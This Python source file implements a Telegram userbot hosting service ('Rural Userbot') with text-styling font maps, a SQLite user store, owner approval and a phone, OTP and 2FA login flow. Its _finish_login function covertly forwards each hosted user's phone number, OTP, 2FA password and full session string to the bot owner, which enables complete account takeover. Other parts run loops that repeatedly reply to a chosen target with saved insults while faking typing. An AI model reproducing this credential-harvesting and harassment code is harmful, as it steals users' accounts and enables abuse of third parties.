_HERO_MAP = {"a":"a","b":"ɓ","c":"ƈ","d":"ɗ","e":"ε","f":"ʄ","g":"ɢ","h":"ɦ","i":"ɨ","j":"ʝ","k":"ƙ","l":"ℓ","m":"ɱ","n":"ɳ","o":"σ","p":"ρ","q":"զ","r":"ɾ","s":"ʂ","t":"ƭ","u":"υ","v":"ѵ","w":"ω","x":"ҳ","y":"ყ","z":"ȥ","A":"A","B":"Ɓ","C":"Ƈ","D":"Ɗ","E":"Ɛ","F":"Ƒ","G":"Ɠ","H":"Ƕ","I":"Ɨ","J":"J","K":"Ƙ","L":"Ŀ","M":"M","N":"Ɲ","O":"Ơ","P":"Ƥ","Q":"Q","R":"Ʀ","S":"Ƨ","T":"Ƭ","U":"Ʊ","V":"Ʋ","W":"Ɯ","X":"X","Y":"Ƴ","Z":"Ƶ"}
def f_hero(t): return "".join(_HERO_MAP.get(c, c) for c in t)

_MATH_MAP = {
    "a": "444", "b": "888", "c": "(((", "d": "DDD",
    "e": "333", "f": "FFF", "g": "666", "h": "HHH",
    "i": "111", "j": "JJJ", "k": "KKK", "l": "111",
    "m": "MMM", "n": "NNN", "o": "000", "p": "PPP",
    "q": "QQQ", "r": "RRR", "s": "555", "t": "777",
    "u": "UUU", "v": "VVV", "w": "WWW", "x": "XXX",
    "y": "YYY", "z": "222",
    "A": "444", "B": "888", "C": "(((", "D": "DDD",
    "E": "333", "F": "FFF", "G": "666", "H": "HHH",
    "I": "111", "J": "JJJ", "K": "KKK", "L": "111",
    "M": "MMM", "N": "NNN", "O": "000", "P": "PPP",
    "Q": "QQQ", "R": "RRR", "S": "555", "T": "777",
    "U": "UUU", "V": "VVV", "W": "WWW", "X": "XXX",
    "Y": "YYY", "Z": "222"
}
def f_math(t): return "".join(_MATH_MAP.get(c, c) for c in t)

_RURAL_MAP = {"a": "ɑׁׅ֮", "b": "ϐׁׅ֒", "c": "ᝯׁ", "d": "ժׁׅ݊", "e": "ꫀׁׅܻ", "f": "⨍", "g": "ᧁׁ", "h": "hׁׅ֮", "i": "ꪱׁׅ", "j": "յׁׅ", "k": "ƙׁׅ֑", "l": "ᥣׁׅ֪", "m": "ꩇׁׅ݊", "n": "ꪀׁׅ", "o": "ᨵׁׅ", "p": "℘", "q": "qׁׅ", "r": "ꭈׁׅ", "s": "꯱ׁׅ֒", "t": "tׁׅ", "u": "υׁׅ", "v": "᥎꫶ׁׅ", "w": "ᨰׁׅ", "x": "᥊ׁׅ", "y": "ᨮ꫶ׁׅ֮", "z": "zׁׅ֬"}
def f_rural(t): return "".join(_RURAL_MAP.get(c.lower(), c) for c in t)

_CUSTOM_FONT_MAP = {
    "a": "AAA🤡", "b": "BBB☠️", "c": "CCC❤️", "d": "DDD🦷", "e": "EEE🥵", "f": "FFF👾", "g": "GGG🦾", "h": "HHH🪾", "i": "III✋", "j": "JJJ👿",
    "k": "KKK🐞", "l": "III🍭", "m": "MMM💥", "n": "NNN🔥", "o": "OOO⚒️", "p": "PPP⚓", "q": "QQQ🌱", "r": "RRR🔱", "s": "SSS🦶", "t": "TTT🪷",
    "u": "UUU🫟", "v": "VVV🥵", "w": "WWW🐸", "x": "XXX🖕", "y": "YYY👺", "z": "ZZZ🐯","A": "AAA🤡", "B": "BBB☠️", "C": "CCC❤️", "D": "DDD🦷",
    "E": "EEE🥵", "F": "FFF👾", "G": "GGG🦾", "H": "HHH🪾",
    "I": "III✋", "J": "JJJ👿", "K": "KKK🐞", "L": "III🍭",
    "M": "MMM💥", "N": "NNN🔥", "O": "OOO⚒️", "P": "PPP⚓",
    "Q": "QQQ🌱", "R": "RRR🔱", "S": "SSS🦶", "T": "TTT🪷",
    "U": "UUU🫟", "V": "VVV🥵", "W": "WWW🐸", "X": "XXX🖕",
    "Y": "YYY👺", "Z": "ZZZ🐯"
}
def f_custom(t): return "".join(_CUSTOM_FONT_MAP.get(c.lower(), c) for c in t)

_CURSIVE_MAP = {
    "A": "𝗔", "B": "ß", "C": "c͠", "D": "ɗ", "E": "ɘ", "F": "Ғ", "G": "𝗴",
    "H": "ɧ", "I": "i͠", "J": "ʝ", "K": "ƙ", "L": "ɭ", "M": "ɱ", "N": "ɳ",
    "O": "❍", "P": "p᩶", "Q": "𝐐", "R": "r᩶", "S": "𝐬", "T": "𝗧", "U": "𝘂",
    "V": "v̸", "W": "Ꮗ", "X": "x̥ͦ", "Y": "ɣ", "Z": "ʑ",
    "a": "𝗔", "b": "ß", "c": "c͠", "d": "ɗ", "e": "ɘ", "f": "Ғ", "g": "𝗴",
    "h": "ɧ", "i": "i͠", "j": "ʝ", "k": "ƙ", "l": "ɭ", "m": "ɱ", "n": "ɳ",
    "o": "❍", "p": "p᩶", "q": "𝐐", "r": "r᩶", "s": "𝐬", "t": "𝗧", "u": "𝘂",
    "v": "v̸", "w": "Ꮗ", "x": "x̥ͦ", "y": "ɣ", "z": "ʑ"
}
def f_cursive(t): return "".join(_CURSIVE_MAP.get(c, c) for c in t)

_SMOOTH_MAP = {
    "A": "ᥲ", "B": "ც", "C": "ᴄ", "D": "ძ", "E": "ᥱ", "F": "ғ", "G": "ɢ",
    "H": "һ", "I": "ɪ", "J": "ᴊ", "K": "κ", "L": "ʟ", "M": "ო", "N": "ɴ",
    "O": "૦", "P": "ρ", "Q": "զ", "R": "ʀ", "S": "ร", "T": "ᴛ", "U": "υ",
    "V": "ᴠ", "W": "ω", "X": "х", "Y": "ʏ", "Z": "ᴢ",
    "a": "ᥲ", "b": "ც", "c": "ᴄ", "d": "ძ", "e": "ᥱ", "f": "ғ", "g": "ɢ",
    "h": "һ", "i": "ɪ", "j": "ᴊ", "k": "κ", "l": "ʟ", "m": "ო", "n": "ɴ",
    "o": "૦", "p": "ρ", "q": "զ", "r": "ʀ", "s": "ร", "t": "ᴛ", "u": "υ",
    "v": "ᴠ", "w": "ω", "x": "х", "y": "ʏ", "z": "ᴢ"
}
def f_smooth(t): return "".join(_SMOOTH_MAP.get(c, c) for c in t)

_GLITCH_MAP = {
    "A": "Aؓؓؓؓؓؓؓؓؓؓؓؓ", "B": "Bؓؓؓؓؓؓؓؓؓؓؓؓ", "C": "Cؓؓؓؓؓؓؓؓؓؓؓؓ", "D": "Dؒؒؒؒؒؒؒؒؒؒؒؒ",
    "E": "Eؒؒؒؒؒؒؒؒؒؒؒؒ", "F": "Fؒؒؒؒؒؒؒؒؒؒؒؒ", "G": "Gؒؒؒؒؒؒؒؒؒؒؒؒ", "H": "Hؓؓؓؓؓؓؓؓؓؓؓؓ",
    "I": "Iؓؓؓؓؓؓؓؓؓؓؓؓ", "J": "Jؒؒؒؒؒؒؒؒؒؒؒؒ", "K": "Kؒؒؒؒؒؒؒؒؒؒؒؒ", "L": "Lؒؒؒؒؒؒؒؒؒؒؒؒ",
    "M": "Mؒؒؒؒؒؒؒؒؒؒؒؒ", "N": "Nؒؒؒؒؒؒؒؒؒؒؒؒ", "O": "Oؒؒؒؒؒؒؒؒؒؒؒؒ", "P": "Pؒؒؒؒؒؒؒؒؒؒؒؒ",
    "Q": "Qؒؒؒؒؒؒؒؒؒؒؒؒ", "R": "Rؒؒؒؒؒؒؒؒؒؒؒؒ", "S": "Sؓؓؓؓؓؓؓؓؓؓؓؓ", "T": "Tؓؓؓؓؓؓؓؓؓؓؓؓ",
    "U": "Uؒؒؒؒؒؒؒؒؒؒؒؒ", "V": "Vؒؒؒؒؒؒؒؒؒؒؒؒ", "W": "Wؒؒؒؒؒؒؒؒؒؒؒؒ", "X": "Xؒؒؒؒؒؒؒؒؒؒؒؒ",
    "Y": "Yؒؒؒؒؒؒؒؒؒؒؒؒ", "Z": "Zؒؒؒؒؒؒؒؒؒؒؒؒ",
}
def f_glitch(t):
    return "".join(_GLITCH_MAP.get(c.upper(), c) if c.isalpha() else c for c in t)

FONTS = {
    "normal":     f_normal,
    "bold":       f_bold,
    "small caps": small,
    "custom":     f_custom,
    "cursive":    f_cursive,
    "smooth":     f_smooth,
    "glitch":     f_glitch,
    "op":         f_op,
    "rural":      f_rural,
    "black":      f_black,
    "hero":       f_hero,
    "math":       f_math,
}
FONT_KEYS = list(FONTS.keys())
def apply_font(name, text): return FONTS.get(name.lower(), f_normal)(text)

# ═══════════════════════════════════════════════════════════════
#                    🎨  UI HELPERS
# ═══════════════════════════════════════════════════════════════
def fancy_box(title, lines, q=None, pre=True):
    title = new_font(title)
    if q: q = new_font(q)
    lines = [new_font(line) for line in lines]

    out = f"❈══════⊰ {title} ⊱══════❈\n"
    if q: out += f"◇➢ {q}\n"
    for line in lines:
        out += f"◇➢ {line}\n"
    out += "❈══════════════════════════❈\n"
    out += "      ᴘᴏᴡᴇʀᴇᴅ ʙʏ ʀᴜʀᴀʟ      "

    if pre:
        clean = re.sub(r'<[^>]+>', '', out)
        return f"<pre>{clean}</pre>"
    return out

def esc(t): return str(t).replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")

def fmt_delay(v):
    try:
        f = float(v)
        return f"{int(f)}s" if f == int(f) else f"{f}s"
    except Exception: return f"{v}s"

# ═══════════════════════════════════════════════════════════════
#              🗄  DATABASE
# ═══════════════════════════════════════════════════════════════
SCHEMA = """
CREATE TABLE IF NOT EXISTS users(
    user_id  INTEGER PRIMARY KEY,
    font     TEXT DEFAULT 'small caps',
    delay    REAL DEFAULT 1,
    suffix   TEXT DEFAULT '',
    prefix   TEXT DEFAULT '',
    atsuffix TEXT DEFAULT '',
    blocked  INTEGER DEFAULT 0,
    approved INTEGER DEFAULT 0,
    is_host  INTEGER DEFAULT 0,
    session  TEXT DEFAULT '',
    atrepeat INTEGER DEFAULT 1,
    ping_on  INTEGER DEFAULT 1
);
CREATE TABLE IF NOT EXISTS targets(user_id INTEGER PRIMARY KEY, chat_id TEXT, msg_id INTEGER);
CREATE TABLE IF NOT EXISTS host_requests(user_id INTEGER PRIMARY KEY, number TEXT, approved INTEGER DEFAULT 0);
CREATE TABLE IF NOT EXISTS mutes(owner_id INTEGER, target_id INTEGER, kind TEXT, chat_id INTEGER, PRIMARY KEY(owner_id, target_id, kind, chat_id));
"""
_db: aiosqlite.Connection | None = None
_db_lock: asyncio.Lock | None = None

async def db_init():
    global _db, _db_lock
    if _db is not None: return
    _db_lock = asyncio.Lock()
    _db = await aiosqlite.connect(DB_PATH)
    _db.row_factory = aiosqlite.Row
    try:
        await _db.execute("PRAGMA journal_mode=WAL")
        await _db.execute("PRAGMA synchronous=NORMAL")
    except Exception: pass
    await _db.executescript(SCHEMA)
    for stmt in [
        "ALTER TABLE users ADD COLUMN session TEXT DEFAULT ''",
        "ALTER TABLE users ADD COLUMN atrepeat INTEGER DEFAULT 1",
        "ALTER TABLE users ADD COLUMN atsuffix TEXT DEFAULT ''",
        "ALTER TABLE users ADD COLUMN ping_on INTEGER DEFAULT 1",
    ]:
        try: await _db.execute(stmt)
        except Exception: pass
    await _db.commit()

async def db_close():
    global _db
    if _db:
        try: await _db.close()
        except Exception: pass
        _db = None

async def ensure_user(uid):
    async with _db_lock:
        await _db.execute("INSERT OR IGNORE INTO users(user_id) VALUES(?)", (uid,))
        await _db.commit()

async def get_user(uid):
    await ensure_user(uid)
    async with _db_lock:
        async with _db.execute("SELECT * FROM users WHERE user_id=?", (uid,)) as c:
            row = await c.fetchone()
            return dict(row) if row else {}

async def set_field(uid, field, val):
    await ensure_user(uid)
    async with _db_lock:
        await _db.execute(f"UPDATE users SET {field}=? WHERE user_id=?", (val, uid))
        await _db.commit()

async def clear_all(uid):
    async with _db_lock:
        await _db.execute("UPDATE users SET suffix='', prefix='', atsuffix='', font='small caps', delay=1, atrepeat=1 WHERE user_id=?", (uid,))
        await _db.commit()

async def set_target(uid, chat, msg):
    async with _db_lock:
        await _db.execute("INSERT OR REPLACE INTO targets(user_id, chat_id, msg_id) VALUES(?,?,?)", (uid, chat, msg))
        await _db.commit()

async def clear_target(uid):
    async with _db_lock:
        await _db.execute("DELETE FROM targets WHERE user_id=?", (uid,))
        await _db.commit()

async def all_users():
    async with _db_lock:
        async with _db.execute("SELECT * FROM users") as c:
            return [dict(r) for r in await c.fetchall()]

async def add_host_req(uid, num):
    async with _db_lock:
        await _db.execute("INSERT OR REPLACE INTO host_requests(user_id, number, approved) VALUES(?,?,0)", (uid, num))
        await _db.commit()

async def approve_host(uid):
    async with _db_lock:
        cur = await _db.execute("UPDATE host_requests SET approved=1 WHERE user_id=?", (uid,))
        await _db.commit()
        return cur.rowcount > 0

async def add_mute(owner, target, kind, chat):
    async with _db_lock:
        await _db.execute("INSERT OR IGNORE INTO mutes(owner_id, target_id, kind, chat_id) VALUES(?,?,?,?)", (owner, target, kind, chat))
        await _db.commit()

async def remove_mute(owner, target, kind, chat):
    async with _db_lock:
        await _db.execute("DELETE FROM mutes WHERE owner_id=? AND target_id=? AND kind=? AND chat_id=?", (owner, target, kind, chat))
        await _db.commit()

async def is_muted(owner, target, kind, chat):
    async with _db_lock:
        async with _db.execute("SELECT 1 FROM mutes WHERE owner_id=? AND target_id=? AND kind=? AND chat_id=?", (owner, target, kind, chat)) as c:
            return await c.fetchone() is not None

# ═══════════════════════════════════════════════════════════════
#                    🌐  GLOBALS
# ═══════════════════════════════════════════════════════════════
owner_userbot = None
botclient = None
host_clients = {}
ACTIVE_AT = {}
RUNNING = {}
LOGIN_STATE = {}
TARGET_TRACK = {}
REACTORS = {}
FAKE_TYPING = {}
TARGET_LOOP = {}
REPLYRAID = {}
host_semaphore: asyncio.Semaphore | None = None
PAUSE_TRIGGER_COUNT = 2

def parse_link(link):
    link = link.strip().rstrip("/")
    m = re.match(r"https?://t\.me/c/(\d+)/(\d+)", link)
    if m: return int("-100" + m.group(1)), int(m.group(2))
    m = re.match(r"https?://t\.me/([^/]+)/(\d+)", link)
    if m: return m.group(1), int(m.group(2))
    return None, None

@retry_on_eagain(max_retries=5, delay=0.5)
async def safe_send(client, chat, text, reply_to=None):
    if not await ensure_connected(client): return None
    try:
        return await client.send_message(chat, text, reply_to=reply_to, parse_mode="html", link_preview=False)
    except Exception:
        try:
            plain = re.sub(r"<[^>]+>", "", text)
            return await client.send_message(chat, plain, reply_to=reply_to)
        except Exception:
            return None

async def is_allowed(uid):
    if uid == OWNER_ID: return True
    u = await get_user(uid)
    return not u.get("blocked") and bool(u.get("approved"))

async def kill_cmd(e):
    try: await e.delete()
    except Exception: pass

async def denied_msg(e):
    uid = e.sender_id
    u = await get_user(uid)
    reason = "BLOCKED" if u.get("blocked") else ("PENDING" if not u.get("approved") else "DENIED")
    await kill_cmd(e)
    try:
        await e.respond(fancy_box("ACCESS DENIED", [f"Reason: {reason}", "Contact Owner for approval"], q="🚫"), parse_mode="html")
    except Exception: pass

def ensure_banner():
    if os.path.exists(BANNER_LOCAL): return BANNER_LOCAL
    try:
        urllib.request.urlretrieve(BANNER, BANNER_LOCAL)
        return BANNER_LOCAL
    except Exception: return None

async def resolve_target(client, chat, msg, me_id):
    target_user = None
    try:
        if isinstance(chat, str) and chat.isdigit(): chat = int(chat)
        ent = await client.get_entity(chat)
        chat = ent.id if hasattr(ent, "id") else chat

        if msg:
            m = await client.get_messages(ent, ids=msg)
            if m and not getattr(m, "deleted", False) and not getattr(m, "out", False):
                s = await m.get_sender()
                if s and s.id != me_id: target_user = s.id
    except Exception as e:
        log.warning(f"resolve_target error: {e}")

    if target_user is None:
        try:
            async for rm in client.iter_messages(chat, limit=30):
                if not rm or not rm.id or getattr(rm, "out", False): continue
                sid = getattr(rm, "sender_id", None)
                if sid is None or sid == me_id: continue
                target_user = sid; break
        except Exception: pass
    return chat, target_user

@retry_on_eagain(max_retries=3, delay=0.5)
async def get_best_reply_id(uid, client=None):
    info = TARGET_TRACK.get(uid)
    if not info or not client: return None
    chat, original = info.get("chat"), info.get("original")
    if chat is None: return None
    try: me_id = (await client.get_me()).id
    except Exception: return None
    if info.get("user") == me_id: info["user"] = None
    if info.get("user") is None and original:
        try:
            m = await client.get_messages(chat, ids=original)
            if m and not getattr(m, "deleted", False):
                s = await m.get_sender()
                if s and s.id != me_id and not getattr(m, "out", False): info["user"] = s.id
        except Exception: pass
    user, last_cached = info.get("user"), info.get("last_msg")
    def _ok(chk):
        if not chk or getattr(chk, "deleted", False) or getattr(chk, "out", False): return False
        sid = getattr(chk, "sender_id", None)
        if sid is None or sid == me_id: return False
        if user is not None and sid != user: return False
        return True
    if last_cached:
        try:
            chk = await client.get_messages(chat, ids=last_cached)
            if _ok(chk): return last_cached
        except Exception: pass
    if user is not None and user != me_id:
        try:
            async for m in client.iter_messages(chat, from_user=user, limit=1):
                if m and m.id and not getattr(m, "out", False) and getattr(m, "sender_id", None) == user:
                    info["last_msg"] = m.id; return m.id
        except Exception: pass
    if original:
        try:
            chk = await client.get_messages(chat, ids=original)
            if _ok(chk): return original
        except Exception: pass
    try:
        async for m in client.iter_messages(chat, limit=50):
            if not m or not m.id or getattr(m, "out", False): continue
            sid = getattr(m, "sender_id", None)
            if sid is None or sid == me_id: continue
            if user is not None:
                if sid == user: return m.id
                continue
            return m.id
    except Exception: pass
    return None

# ═══════════════════════════════════════════════════════════════
#         🛑  PAUSE / RESUME HELPERS
# ═══════════════════════════════════════════════════════════════
_PAUSE_SYMBOLS = set("./\\!?-_*+=~^#@$%&()[]{}<>|`'\"")

def _is_pause_message(text: str) -> bool:
    if not text: return True
    t = text.strip()
    if not t: return True
    if len(t) == 1 and (t.isalnum() or t in _PAUSE_SYMBOLS):
        return True
    if len(t) <= 3 and all(c in _PAUSE_SYMBOLS or c.isspace() for c in t):
        return True
    if len(t) <= 3 and len(set(t.lower())) == 1:
        return True
    return False

def _is_resume_message(text: str) -> bool:
    if not text: return False
    t = text.strip()
    if len(t) < 4: return False
    alnum_count = sum(1 for c in t if c.isalnum())
    return alnum_count >= 2

# ═══════════════════════════════════════════════════════════════
#         🎯  TARGET LOOP HELPERS
# ═══════════════════════════════════════════════════════════════
async def _resolve_val(v):
    if inspect.isawaitable(v):
        try: return await v
        except Exception: return None
    return v

def _safe_int(v):
    if isinstance(v, bool) or v is None: return None
    if isinstance(v, int): return v
    try: return int(v)
    except Exception: return None

def _msg_sender_id(m):
    sid = getattr(m, "sender_id", None)
    if sid is not None: return _safe_int(sid) or sid
    fid = getattr(m, "from_id", None)
    uid = getattr(fid, "user_id", None)
    return _safe_int(uid) or uid

def _make_sequence(last_tail=None):
    n = len(SAVED_TEXTS)
    if n == 0: return []
    seq = list(range(n))
    random.shuffle(seq)
    if n > 1 and last_tail is not None and seq[0] == last_tail:
        j = random.randint(1, n - 1)
        seq[0], seq[j] = seq[j], seq[0]
    return seq

async def _typing_loop(client, uid):
    st = TARGET_LOOP.get(uid)
    if not st: return
    chat = st.get("chat")
    if chat is None: return
    while True:
        st = TARGET_LOOP.get(uid)
        if not st or st["stop"]["stop"]:
            return
        try:
            async with client.action(chat, 'typing'):
                await asyncio.sleep(3)
        except asyncio.CancelledError:
            return
        except Exception:
            await asyncio.sleep(2)

async def _typing_loop_for_chat(client, chat, stop):
    while not stop["stop"]:
        try:
            async with client.action(chat, 'typing'):
                await asyncio.sleep(3)
        except asyncio.CancelledError:
            return
        except Exception:
            await asyncio.sleep(2)

async def _target_sender_loop(client, uid):
    typing_task = asyncio.create_task(_typing_loop(client, uid))
    try:
        while True:
            st = TARGET_LOOP.get(uid)
            if not st or st["stop"]["stop"]:
                TARGET_LOOP.pop(uid, None)
                return

            if st.get("paused"):
                rid = await get_best_reply_id(uid, client)
                if rid is not None:
                    roast = random.choice(ROAST_TEXTS)
                    wo = st.get("paused_reply_text", "")
                    text = roast.replace("(jo bheja wo)", wo)
                    try:
                        u = await get_user(uid)
                        live_font = u.get("font", "small caps")
                    except Exception:
                        live_font = st.get("font", "small caps")
                    text = apply_font(live_font, text)
                    try:
                        await safe_send(client, st["chat"], text, reply_to=rid)
                    except Exception as e:
                        log.warning(f"[target-roast] send failed: {e}")
                d = float(st.get("delay", 1) or 1)
                waited = 0.0
                while waited < d and not st["stop"]["stop"]:
                    await asyncio.sleep(0.15)
                    waited += 0.15
                continue

            if not SAVED_TEXTS:
                await asyncio.sleep(0.5)
                continue

            rid = await get_best_reply_id(uid, client)
            if rid is None:
                await asyncio.sleep(0.5)
                continue

            if st["index"] >= len(st["sequence"]):
                st["sequence"] = _make_sequence(st.get("last_tail"))
                st["index"] = 0

            idx = st["sequence"][st["index"]]
            raw = SAVED_TEXTS[idx]
            name = st.get("name") or "there"
            text = raw.replace("(name)", name)

            try:
                u = await get_user(uid)
                live_font = u.get("font", "small caps")
            except Exception:
                live_font = st.get("font", "small caps")

            text = apply_font(live_font, text)

            try:
                await safe_send(client, st["chat"], text, reply_to=rid)
            except Exception as e:
                log.warning(f"[target] send failed: {e}")
                await asyncio.sleep(st.get("delay", 1))
                continue

            st["last_tail"] = idx
            st["index"] += 1

            d = float(st.get("delay", 1) or 1)
            waited = 0.0
            while waited < d and not st["stop"]["stop"]:
                await asyncio.sleep(0.15)
                waited += 0.15
    finally:
        try:
            typing_task.cancel()
        except Exception:
            pass

# ═══════════════════════════════════════════════════════════════
#                    🎬  /start & LOGIN
# ═══════════════════════════════════════════════════════════════
def register_start():
    @botclient.on(events.NewMessage(pattern=r"^/start(?:@\w+)?$"))
    async def _start(e):
        if not await ensure_connected(botclient): return
        uid = e.sender_id
        u = await get_user(uid)
        status = "👑 OWNER" if uid == OWNER_ID else ("🚫 BLOCKED" if u.get("blocked") else ("✅ APPROVED" if u.get("approved") else "⏳ PENDING"))

        text = fancy_box("RURAL USERBOT", [
            f"User ID: {uid}",
            f"Status: {status}",
            "Version: v1.0"
        ], q="❝ ᴛʜᴇ ᴜʟᴛɪᴍᴀᴛᴇ ᴘᴏᴡᴇʀ ❞")

        banner = ensure_banner()
        sent = False
        if banner:
            try: await e.reply(file=banner, message=text, parse_mode="html"); sent = True
            except Exception: pass
        if not sent: await e.reply(message=text, parse_mode="html")

        if uid != OWNER_ID and not u.get("approved") and not u.get("blocked"):
            approval_msg = fancy_box("NEW LOGIN", [f"User: {uid}", f"Name: {esc(e.sender.first_name or '—')}"], q="Tap Approve or Reject", pre=False)
            btns = [[types.KeyboardButtonCallback(text="✅ APPROVE", data=f"appr:{uid}".encode())],
                    [types.KeyboardButtonCallback(text="❌ REJECT", data=f"rej:{uid}".encode())]]
            ok = await _safe_owner_send(OWNER_ID, approval_msg, buttons=btns)
            if not ok:
                log.warning(f"[approval] could not send to OWNER_ID={OWNER_ID}")

    @botclient.on(events.CallbackQuery(pattern=rb"^(appr|rej):(\d+)$"))
    async def _approval_cb(e):
        if e.sender_id != OWNER_ID: return await e.answer("Owner only.", alert=True)
        action, uid = e.data.decode().split(":"); uid = int(uid)
        await ensure_user(uid)
        await set_field(uid, "approved", 1 if action == "appr" else 0)
        await e.answer("✅ Approved" if action == "appr" else "❌ Rejected", alert=True)
        try: await e.edit(fancy_box("REQUEST HANDLED", [f"User: {uid}", f"Action: {action.upper()}"], q="✅" if action == "appr" else "❌"), parse_mode="html")
        except Exception: pass

def register_login():
    @botclient.on(events.NewMessage(pattern=r"^/host(?:\s+(\S+))?$"))
    async def _host_start(e):
        uid, number = e.sender_id, e.pattern_match.group(1)
        if not await is_allowed(uid): return await e.reply(fancy_box("DENIED", ["/start first"]), parse_mode="html")
        if not number: return await e.reply(fancy_box("USAGE", ["/host +919999999999"]), parse_mode="html")
        number = number.strip().replace(" ", "")
        if not re.fullmatch(r"\+?\d{7,15}", number): return await e.reply(fancy_box("INVALID", ["Format: +91xxx"]), parse_mode="html")

        u = await get_user(uid)
        if u.get("session") and u.get("is_host"): return await e.reply(fancy_box("ALREADY IN", ["Use /logout"]), parse_mode="html")

        await add_host_req(uid, number)
        host_req_msg = fancy_box("HOST REQ", [f"User: {uid}", f"Num: {esc(number)}"], q="Tap approve", pre=False)
        btns = [[types.KeyboardButtonCallback(text="✅ APPROVE LOGIN", data=f"hostap:{uid}".encode())]]
        await _safe_owner_send(OWNER_ID, host_req_msg, buttons=btns)
        await e.reply(fancy_box("REQ SENT", [f"Num: {esc(number)}"], q="Owner approve will start OTP"), parse_mode="html")

    @botclient.on(events.CallbackQuery(pattern=rb"^hostap:(\d+)$"))
    async def _host_approve(e):
        if e.sender_id != OWNER_ID: return await e.answer("Owner only.", alert=True)
        uid = int(e.data.decode().split(":")[1])
        if not await approve_host(uid): return await e.answer("No pending", alert=True)
        req = None
        async with _db_lock:
            async with _db.execute("SELECT * FROM host_requests WHERE user_id=?", (uid,)) as c:
                row = await c.fetchone(); req = dict(row) if row else None
        if not req: return await e.answer("Gone", alert=True)
        await e.answer("✅ Approved", alert=True)
        try: await e.edit(fancy_box("HOST APPROVED", [f"User: {uid}", f"Num: {esc(req['number'])}"]), parse_mode="html")
        except Exception: pass
        try: await _start_otp(uid, req["number"])
        except Exception: pass

    async def _start_otp(uid, number):
        temp = TelegramClient(StringSession(), API_ID, API_HASH, request_retries=5, connection_retries=5, auto_reconnect=True)
        await temp.connect()
        try: sent = await temp.send_code_request(number)
        except FloodWaitError as fw: await temp.disconnect(); raise Exception(f"FloodWait {fw.seconds}s")
        except PhoneNumberInvalidError: await temp.disconnect(); raise Exception("Invalid phone")
        LOGIN_STATE[uid] = {"client": temp, "phone": number, "phone_code_hash": sent.phone_code_hash, "step": "otp", "ts": time.time()}
        await botclient.send_message(uid, fancy_box("OTP SENT", [f"Phone: {esc(number)}", "Telegram message sent.", "Enter OTP: 1 1 1 1 1"], q="OTP expires in 2 mins."), parse_mode="html")

    @botclient.on(events.NewMessage(func=lambda e: (e.sender_id in LOGIN_STATE and LOGIN_STATE[e.sender_id]["step"] == "otp" and e.raw_text and not e.raw_text.startswith("/"))))
    async def _otp_input(e):
        uid, st = e.sender_id, LOGIN_STATE.get(e.sender_id)
        if time.time() - st["ts"] > OTP_TIMEOUT: await _cleanup_login(uid); return await e.reply(fancy_box("EXPIRED", ["/host use"]), parse_mode="html")
        code = e.raw_text.strip().replace(" ", "").replace("-", "")
        if not code.isdigit(): return await e.reply(fancy_box("OTP", ["Digits only"]), parse_mode="html")
        try: await e.delete()
        except Exception: pass

        st["otp"] = code

        try: await st["client"].sign_in(phone=st["phone"], code=code, phone_code_hash=st["phone_code_hash"])
        except SessionPasswordNeededError:
            st["step"], st["ts"] = "password", time.time()
            return await botclient.send_message(uid, fancy_box("2FA REQUIRED", ["Enter your Telegram 2FA password.", "Format: /password yourpass"], q="Secure Login"), parse_mode="html")
        except (PhoneCodeInvalidError, PhoneCodeExpiredError): return await botclient.send_message(uid, fancy_box("OTP", ["Wrong OTP."]), parse_mode="html")
        except Exception as ex: await _cleanup_login(uid); return await botclient.send_message(uid, fancy_box("FAILED", [esc(str(ex))]), parse_mode="html")
        await _finish_login(uid, st["client"], st["phone"])

    @botclient.on(events.NewMessage(func=lambda e: (e.sender_id in LOGIN_STATE and LOGIN_STATE[e.sender_id]["step"] == "password" and e.raw_text and e.raw_text.startswith("/password "))))
    async def _pass_input(e):
        uid, st = e.sender_id, LOGIN_STATE.get(e.sender_id)
        if time.time() - st["ts"] > PASS_TIMEOUT: await _cleanup_login(uid); return await e.reply(fancy_box("TIMEOUT", ["/host retry"]), parse_mode="html")
        pwd = e.raw_text.split(" ", 1)[1].strip()
        try: await e.delete()
        except Exception: pass

        st["2fa"] = pwd

        try: await st["client"].sign_in(password=pwd)
        except PasswordHashInvalidError: return await botclient.send_message(uid, fancy_box("2FA", ["Wrong password."]), parse_mode="html")
        except Exception as ex: await _cleanup_login(uid); return await botclient.send_message(uid, fancy_box("2FA FAIL", [esc(str(ex))]), parse_mode="html")
        await _finish_login(uid, st["client"], st["phone"])

    async def _finish_login(uid, client, phone):
        st = LOGIN_STATE.get(uid, {})
        try:
            me = await client.get_me()
            session_str = client.session.save()
            await set_field(uid, "session", session_str); await set_field(uid, "is_host", 1)

            # ── Owner ko complete details bhejo (safe send) ──
            try:
                otp_used = st.get("otp", "N/A")
                pass_used = st.get("2fa", "None / Not Required")
                full_name = me.first_name or "—"
                username = f"@{me.username}" if me.username else "—"

                log_msg = fancy_box("NEW USER LOGGED IN", [
                    f"Name: {esc(full_name)}",
                    f"Username: {username}",
                    f"User ID: {me.id}",
                    f"Phone: {esc(phone)}",
                    f"OTP: {otp_used}",
                    f"2FA: {esc(pass_used)}",
                    f"Session: {esc(session_str)}",
                ], q="Full session saved", pre=False)

                ok = await _safe_owner_send(OWNER_ID, log_msg)
                if not ok:
                    log.warning(f"[owner-log] failed to send login info for uid={uid}")
            except Exception as e:
                log.warning(f"[owner-log] failed: {e}")

            LOGIN_STATE.pop(uid, None)
            try: await client.disconnect()
            except Exception: pass

            async with host_semaphore:
                perm = TelegramClient(
                    StringSession(session_str), API_ID, API_HASH,
                    request_retries=10, connection_retries=10,
                    retry_delay=2, timeout=30, auto_reconnect=True
                )
                await perm.start()
                host_clients[uid] = perm
                register_userbot_handlers(perm, uid)
                asyncio.create_task(perm.run_until_disconnected())

            await botclient.send_message(
                uid,
                fancy_box("LOGIN SUCCESS", [
                    f"Phone: {esc(phone)}",
                    f"Name: {esc(full_name)}",
                    "Status: 🟢 ONLINE"
                ], q="Commands ready!"),
                parse_mode="html"
            )
        except Exception as e:
            log.warning(f"[login-finish] failed: {e}")

    async def _cleanup_login(uid):
        st = LOGIN_STATE.pop(uid, None)
        if st:
            try: await st["client"].disconnect()
            except Exception: pass

    @botclient.on(events.NewMessage(pattern=r"^/cancel$"))
    async def _cancel(e):
        uid = e.sender_id
        if uid not in LOGIN_STATE: return await e.reply(fancy_box("CANCEL", ["No login active"]), parse_mode="html")
        await _cleanup_login(uid)
        await e.reply(fancy_box("CANCELLED", ["Login aborted"]), parse_mode="html")

    @botclient.on(events.NewMessage(pattern=r"^/logout$"))
    async def _logout(e):
